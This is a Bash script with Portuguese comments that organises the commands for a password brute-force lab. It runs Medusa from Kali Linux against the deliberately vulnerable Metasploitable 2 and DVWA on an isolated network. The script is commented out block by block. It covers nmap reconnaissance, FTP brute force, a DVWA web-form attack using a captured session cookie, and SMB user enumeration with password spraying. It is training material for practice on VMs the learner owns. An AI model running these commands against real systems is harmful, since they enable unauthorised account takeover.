#!/usr/bin/env bash
# ================================================================================
#  lab.sh — Comandos do laboratório de força bruta com Medusa + Kali Linux
#  USO EXCLUSIVO EM LABORATÓRIO ISOLADO (rede host-only), contra VMs próprias
#  propositalmente vulneráveis (Metasploitable 2 / DVWA).
#
#  Este script NÃO roda tudo de uma vez. Ele documenta e organiza os comandos.
#  Rode cada bloco conscientemente, ajustando o IP do alvo.
# =============================================================================

set -u

# ----- Configuração -----------------------------------------------------------
ALVO="192.168.56.101"          # IP do Metasploitable 2 (ajuste para o seu)
WL_DIR="$(dirname "$0")/../wordlists"
mkdir -p logs

echo "[*] Alvo: $ALVO"
echo "[*] Wordlists em: $WL_DIR"
echo

# ----- Passo 0: conectividade -------------------------------------------------
# ping -c 3 "$ALVO"

# ----- Passo 1: reconhecimento ------------------------------------------------
# nmap -sV -p 21,80,139,445 "$ALVO"

# ----- Cenário 1: FTP ---------------------------------------------------------
# medusa -h "$ALVO" -u msfadmin -P "$WL_DIR/passwords.txt" -M ftp -t 4 -f -v 4
# medusa -h "$ALVO" -U "$WL_DIR/users.txt" -P "$WL_DIR/passwords.txt" -M ftp -t 4 -O logs/ftp.log

# ----- Cenário 2: DVWA (web-form) ---------------------------------------------
# Defina o PHPSESSID capturado no navegador (DVWA Security = Low):
# COOKIE="PHPSESSID=COLE_AQUI; security=low"
# medusa -h "$ALVO" -u admin -P "$WL_DIR/passwords.txt" -M web-form \
#   -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
#   -m FORM-DATA:"GET&username=^USER^&password=^PASS^&Login=Login" \
#   -m DENY-SIGNAL:"Username and/or password incorrect" \
#   -m COOKIE:"$COOKIE" -t 4 -v 4

# ----- Cenário 3: SMB (password spraying) -------------------------------------
# enum4linux -U "$ALVO"
# nmap --script smb-enum-users -p 445 "$ALVO"
# medusa -h "$ALVO" -U "$WL_DIR/users.txt" -p "msfadmin" -M smbnt -t 1 -O logs/smb.log
# medusa -h "$ALVO" -U "$WL_DIR/users.txt" -P "$WL_DIR/spray-passwords.txt" -M smbnt -t 1

echo "[*] Descomente e rode cada bloco conforme a etapa do laboratório."
